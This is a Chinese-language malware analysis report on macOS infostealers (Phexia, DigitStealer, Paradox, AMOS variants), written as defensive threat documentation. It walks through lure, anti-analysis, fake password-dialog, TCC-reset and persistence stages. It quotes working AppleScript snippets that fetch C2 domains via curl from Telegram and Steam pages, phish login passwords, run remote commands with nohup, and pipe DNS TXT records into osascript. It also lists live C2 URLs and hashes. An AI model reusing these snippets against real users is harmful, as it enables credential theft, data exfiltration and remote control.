# [事件] Phexia与新一代macOS窃密木马强杀终端分析工具后调用tccutil清空隐私历史逼迫重弹TCC授权窗窃密案

* **攻击类型**：macOS 信息窃密与持久化后门（Malware-as-a-Service）· 恶意广告（Malvertising）/ 假应用 DMG / ClickFix 终端诱骗 + 强杀 Terminal 进程反分析 + `osascript` 仿系统设置口令欺骗 + `tccutil reset All` 隐私权限决策重置逼迫重弹 TCC 弹窗 + Dead Drop Resolver（DDR）/ DNS TXT 隐蔽通联
* **活跃时间与地区**：2024–2025 年持续高发（SentinelOne 2024 年度盘点记录 `AMOS`/`Banshee`/`Cuckoo`/`Poseidon` 激增；Objective-See 2025 年度报告记录 `Phexia` 于 2025 年 10 月被捕获、`DigitStealer` 与 `Paradox` 于 2025 年 11 月曝光，关联实样 `WaveShaper` 归档于 2026 年） · 全球范围针对个人及企业 macOS 终端（Objective-See 引述 Moonlock Lab 统计指出过去三年 macOS 市场份额增长 **60%**，驱动恶意样本规模化爆发；其中 `DigitStealer` 专门设置地理围栏跳过 `ru`/`ua`/`by` 等 11 个独联体及周边国家语言环境；`Paradox` 借恶意 Cursor 扩展 `ether.solidity` 自 2025 年 11 月 24 日起在 Open VSX 刷出逾 **11.7 万**次下载量）
* **涉事软件与样本**：
  * **核心恶意家族**：`Phexia`（MaaS 窃密与反向 Shell 后门，Moonlock Labs 对比确认其窃密部分与 `Mac.c` 代码相似度约 **85%**，与 `AMOS`、`MacSync` 共享核心功能与目标列表）、`DigitStealer`（JXA 多阶段窃密与后门）、`AMOS Atomic` / `Banshee` / `Cuckoo` / `Poseidon` / `Odyssey` / `SHAMOS`、`Paradox`
  * **伪装载体与投递渠道**：仿冒 `DynamicLake.dmg`（假站点 `https[:]//dynamiclake[.]org`，正版开发者 Team ID 为 `XT766AV9R9`；镜像内诱导将 `Drag into Terminal.msi` 拖入终端执行）、Open VSX 投毒扩展 `ether.solidity`、虚假 Safeguard 人机验证页（`ClickFix`）及搜索引擎恶意广告
  * **涉案 C2、Dead Drop Resolver 与关键路径**：
    * `Phexia`：`https://t.me/phefuckxiabot`、`https://steamcommunity.com/id/phefuckxia`（DDR 解析节点），持久化 LaunchAgent `~/Library/LaunchAgents/com.<user>.gfskjsnghdjsvuxj.plist`（标签 `com.test.simple`）及加载器 `/Users/user/Library/gfskjsnghdjsvuxj`（`BuildTXD = 9e410d7320e53cfa145597824b9f6060`）
    * `DigitStealer`：`https://67e5143a9ca7d2240c137ef80f2641d6.pages.dev/*.aspx`（Cloudflare Pages 载荷托管）、`https://goldenticketsshop.com`（`/api/credentials`、`/api/grabber`、`/api/log` 及 DNS TXT C2，持久化 `~/Library/LaunchAgents/goldenticketsshop.com.plist`）
    * `Paradox` 临时载荷 `/tmp/xoxoxoxxx`；`SHAMOS` / 假验证码线索 `82.115.223.9/contact`
  * **关联本地实测样本（已落盘归档）**：`WaveShaper`（二进制落盘名 `com.apple.act.mond`，SHA-256：`92ff08773995ebc8d55ec4b8e1a225d0d1e51efa4ef88b8849d0071230c9645a`，归档包 `WaveShaper.zip` SHA-256：`1b5c389b90a554eace3b1e65f5b775933ccaa00dc4c517ff534046f92eebdc09`，`657,424` 字节双架构 Mach-O Universal Fat，无签名证书但内含 `/usr/bin/osascript`、`PropertyList-1.0.dtd`、`std::__fs::filesystem` 目录遍历及 `libcurl.4` 符号）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：恶意广告、假应用 DMG 与 ClickFix 诱骗绕过 Gatekeeper 启动执行

* **行为序列与强迫交互**：
  1. **MaaS 分发渠道（`Phexia` 等家族）**：采用恶意软件即服务（MaaS）模式，由下游推广团队（traffer teams）通过搜索引擎恶意广告与社会工程学页面大规模投放，或借助虚假 Safeguard 验证码页面（`ClickFix`，如 COOKIE SPIDER 投递 `SHAMOS`、研究者 `g0njxa` 捕获的仿 Safeguard 网页）诱导用户在终端粘贴执行恶意命令。
  2. **假 DMG 拖入终端绕过 Gatekeeper（`DigitStealer`）**：受害者访问仿冒网站 `https[:]//dynamiclake[.]org` 下载未签名的 `DynamicLake.dmg`；挂载镜像后，界面提示用户将 `Drag into Terminal.msi` 拖入 Terminal 运行，借由用户手动在终端触发从而绕过 macOS Gatekeeper 拦截。
  3. **供应链 IDE 扩展投毒（`Paradox`）**：开发者在 Open VSX 注册表搜索 Solidity 插件时，遇到刷至 11.7 万下载量的恶意 Cursor 扩展 `ether.solidity`，安装即执行恶意 `webpack.js` 释放并清除 `com.apple.quarantine` 属性后运行 `/tmp/xoxoxoxxx`。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（Objective-See 披露假软件与 ClickFix 诱骗引导）】**
> * `DynamicLake.dmg` 挂载后展示安装指引，要求用户将文件拖入 Terminal 启动，借此绕开 Gatekeeper 保护机制；ClickFix 假验证码页面则诱导受害者复制看似正常的命令并在 Terminal 中粘贴执行。

#### 阶段 2：强杀全机 Terminal 进程反分析与环境围栏校验

* **行为序列与强迫交互**：
  1. **暴力终止终端与监控工具（`Phexia`）**：`Phexia` 安装器一旦启动，立即激进地终止系统中所有正在运行的 `Terminal` 实例（`aggressively terminates all running Terminal instances`），试图中断受害者排查或安全人员的 `FileMonitor` 等终端内监控进程。
  2. **地理围栏与 Apple Silicon 硬件检测（`DigitStealer`）**：核心脚本先读取 `NSGlobalDomain AppleLocale`，若匹配 `ru`、`ua`、`by`、`am`、`az`、`kz`、`kg`、`md`、`tj`、`uz`、`ge` 任一国家/地区代码即刻退出；随后通过 `sysctl` 检测 `hw.optional.arm.FEAT_SSBS`、`FEAT_BTI`、`FEAT_ECV`、`FEAT_RPRES` 等新代 Apple Silicon 安全特性，确保仅在真实新款硬件而非缺失特性支持的分析沙箱中继续执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（静默进程查杀与环境探测阶段）。

#### 阶段 3：`osascript` 假系统设置密码窗诱骗与 `tccutil reset All` 重置隐私授权

* **行为序列与强迫交互**：
  1. **伪造 `System Preferences` 密码弹窗（`Phexia` / `DigitStealer` / `Paradox` / `AMOS` 系）**：由于 macOS 钥匙串（Keychain）等敏感凭据需要用户开机密码才能解锁，多款家族统一调用系统工具 `osascript` 执行 `display dialog ... with hidden answer`，将输入框遮蔽为密文圆点，在标题与警告图标的掩护下死循环或多次重试逼迫用户输入明文登录密码；`Phexia` 调 `checkPassword()` 校验、`DigitStealer` 调 `dscl ... -authonly` 本地验密（无论对错均外传至 `/api/credentials`）。
  2. **清空 TCC 历史拒绝记录迫使重新弹窗（`DigitStealer`）**：为突破 macOS 透明度、同意与控制（TCC）机制对 `Desktop`、`Documents`、`Downloads` 等受保护目录的拦截，脚本在用户态尽最大努力执行 `tccutil reset All` 命令，抹除用户过往的 TCC 授权/拒绝决策记录，使后续访问敏感目录时重新弹出系统 TCC 目录权限确认窗，诱导用户在安装软件的语境下点击“允许”。
* **真实诱骗原话 / 界面文案**：

> **【`Phexia` 二阶段 AppleScript 假「系统偏好设置」密码弹窗原文】**
> * 弹窗标题：`"System Preferences"`
> * 弹窗正文（含警告图标与 `"Continue"` 按钮）：`"To run the application you need to change the settings for its operation\n\nPlease enter your password:"`（要运行该应用程序，您需要更改其运行设置\n\n请输入您的密码：）
>
> **【`DigitStealer` AppleScript 密码弹窗与输错重试原文】**
> * 首次提示：`"Please enter your password to continue:"`（请输入您的密码以继续：）
> * 验密失败重试提示：`"Incorrect password. Please try again:"`（密码不正确。请重试：）
>
> **【`Paradox` 与 `AMOS Atomic` 系列家族通用 `osascript` 密码弹窗原文】**
> * `Paradox`：`"To launch the application, you need to update the system settings \n\nPlease enter your password."`（要启动该应用程序，您需要更新系统设置\n\n请输入您的密码。——标题 `"System Preferences"`）
> * `AMOS` / `Banshee` / `Cuckoo` / `Poseidon`（SentinelOne 披露）：`"Please enter your password to proceed."`（请输入您的密码以继续。）

#### 阶段 4：持久化驻留（LaunchAgent / DDR）、文档洗劫与电子钱包替换

* **行为序列与强迫交互**：
  1. **LaunchAgent 持久化与隐蔽通联**：
     * `Phexia` 写入 `~/Library/LaunchAgents/com.<user>.gfskjsnghdjsvuxj.plist`（`RunAtLoad = true`），每次登录由 `osascript` 运行 `/Users/user/Library/gfskjsnghdjsvuxj`，通过 Telegram 频道 `https://t.me/phefuckxiabot` 与 Steam 个人主页 `https://steamcommunity.com/id/phefuckxia`（Dead Drop Resolver）解析实时 C2 域名，并每 30 秒轮询 `task.php` 接收反向 Shell 命令后台静默执行。
     * `DigitStealer` 写入 `~/Library/LaunchAgents/goldenticketsshop.com.plist`，定时通过 `dig +short TXT goldenticketsshop.com @8.8.8.8` 从 DNS TXT 记录动态拉取 JXA 后门脚本执行。
  2. **目录窃密与加密打包上传**：`DigitStealer` 在 `/tmp/` 下建立随机目录，收集 `Desktop`、`Documents`、`Downloads` 目录内所有小于 **100 KB** 的文件，导出全部苹果备忘录（Notes）为文本，连同硬件 UUID MD5 哈希打包为 ZIP 上传至 `https://goldenticketsshop.com/api/grabber` 并清理本地痕迹。
  3. **跨应用投毒与钱包收割**：`DigitStealer` 进一步拉取 JXA 载荷替换 `Ledger Live` 客户端的 `app.asar` 以持续窃取助记词与交易详情，并搜刮 `login.keychain-db`、`Telegram Desktop/tdata`、`OpenVPN Connect/profiles` 以及 `Electrum`、`Exodus`、`Coinomi`、`atomic`、`Wasabi`、`Monero`、`Trezor`、`Binance`、`Tonkeeper` 等 15 类桌面加密钱包数据。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体界面诱骗原话。

---

### 真实样本静态逆向与代码对抗特征

1. **`Phexia` Dead Drop Resolver 与伪系统弹窗代码（Objective-See 实证）**：
   * 持久化加载器从 Telegram 与 Steam 页面 HTML 提取当前活跃 C2 域名：
     ```applescript
     set domain to do shell script "curl -s https://t.me/phefuckxiabot | sed -n 's/.*<span dir=\"auto\">\\([^<]*\\)<\\/span>.*/\\1/p'"
     set domain to do shell script "curl -s https://steamcommunity.com/id/phefuckxia | sed -n 's/.*<span class=\\\"actual_persona_name\\\">\\([^<]*\\)<\\/span>.*/\\1/p'"
     ```
   * 二阶段密码采集循环（`with hidden answer` 掩码输入）：
     ```applescript
     set result to display dialog "To run the application you need to change the settings for its operation\n\nPlease enter your password:" default answer "" with icon caution buttons {"Continue"} default button "Continue" giving up after 150 with title "System Preferences" with hidden answer
     ```
   * 远控轮询执行（`nohup sh -c` 后台脱壳运行）：
     ```applescript
     do shell script "nohup sh -c " & quoted form of taskData & " > /dev/null 2>&1 < /dev/null &"
     ```

2. **`DigitStealer` TCC 重置与密码验证片段（Objective-See 实证）**：
   * 第一阶段脚本使用 `display dialog promptFirst default answer "" with hidden answer buttons {"OK"} default button "OK" with icon note` 诱骗口令并经 `dscl ... -authonly` 核验后回传 `/api/credentials`，紧接着执行 `tccutil reset All` 重置 TCC 权限决策并收集 `< 100000` 字节文件打包上传 `/api/grabber`；
   * 持久化 `goldenticketsshop.com.plist` 利用 `dig +short TXT ${DOMAIN} @8.8.8.8` 动态管道送入 `osascript -l JavaScript`。

3. **2024–2025 `AMOS` / `Paradox` 等家族反静态对抗演进（SentinelOne 与 Objective-See 实证）**：
   * SentinelOne 指出 `Amos Atomic`、`Banshee`、`Cuckoo`、`Poseidon` 的 2024 变体为逃避静态字符串扫描，在 C++ 二进制中使用 Base32 编码隐藏 `osascript` 脚本，或直接从远端 URL 拉取至内存中执行（`"the osascript is loaded in memory after being retrieved from a remote URL"`）。

4. **本地实测 `WaveShaper`（`com.apple.act.mond` / `92ff0877`）静态逆向锚点**：
   * **文件形态与命名伪装**：`657,424` 字节双架构 Mach-O Universal Fat（文件头 `cafebabe00000002`），落盘文件名伪装为苹果系统守护进程 `com.apple.act.mond`，但未检出有效代码签名证书（`bin_certs` 为空）。
   * **高敏字符串与符号表**：二进制明文命中 `/usr/bin/osascript` 及 `http://www.apple.com/DTDs/PropertyList-1.0.dtd`；x86_64 切片（`ncmds=19`，`sym_count=2765`）导入 `libcurl.4` 并包含 C++17 文件系统遍历与元数据采集符号 `__Z10getCreatedRKNSt3__14__fs10filesystem4pathE`、`__Z11getModifiedRKNSt3__14__fs10filesystem4pathE`、`__ZNKSt3__14__fs10filesystem18directory_iterator13__dereferenceEv` 与 `__ZNKSt3__14__fs10filesystem15directory_entry10__get_sizeB8ne200100EPNS_10error_codeE`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [The Mac Malware of 2025: Phexia Stealer Executing tccutil reset All & osascript Harvesting - Objective-See](https://objective-see.org/blog/blog_0x84.html)
  * [2024–2025 macOS Malware Review: AppleScript hidden answer Password Spoofing - SentinelOne](https://www.sentinelone.com/blog/2024-macos-malware-review-infostealers-backdoors-and-apt-campaigns-targeting-the-enterprise)
* **真实下载样本**：
  * `WaveShaper`（`com.apple.act.mond`）：SHA-256 `92ff08773995ebc8d55ec4b8e1a225d0d1e51efa4ef88b8849d0071230c9645a` · 本地样本总库：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/raw_archives/WaveShaper_92ff08773995_WaveShaper.zip` 与 `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/payloads/WaveShaper_92ff08773995ebc8.mond`（[本地样本分析](../../../../%5B%E5%85%B6%E4%BB%96%E7%94%A8%E6%88%B7%E8%A1%8C%E4%B8%BA%E8%AF%B1%E9%AA%97%5D%20Other%20User-Action%20Deception/%5Bsample%5D%20macOS_WaveShaper_AppleDaemonSpoof_92ff0877.md)）
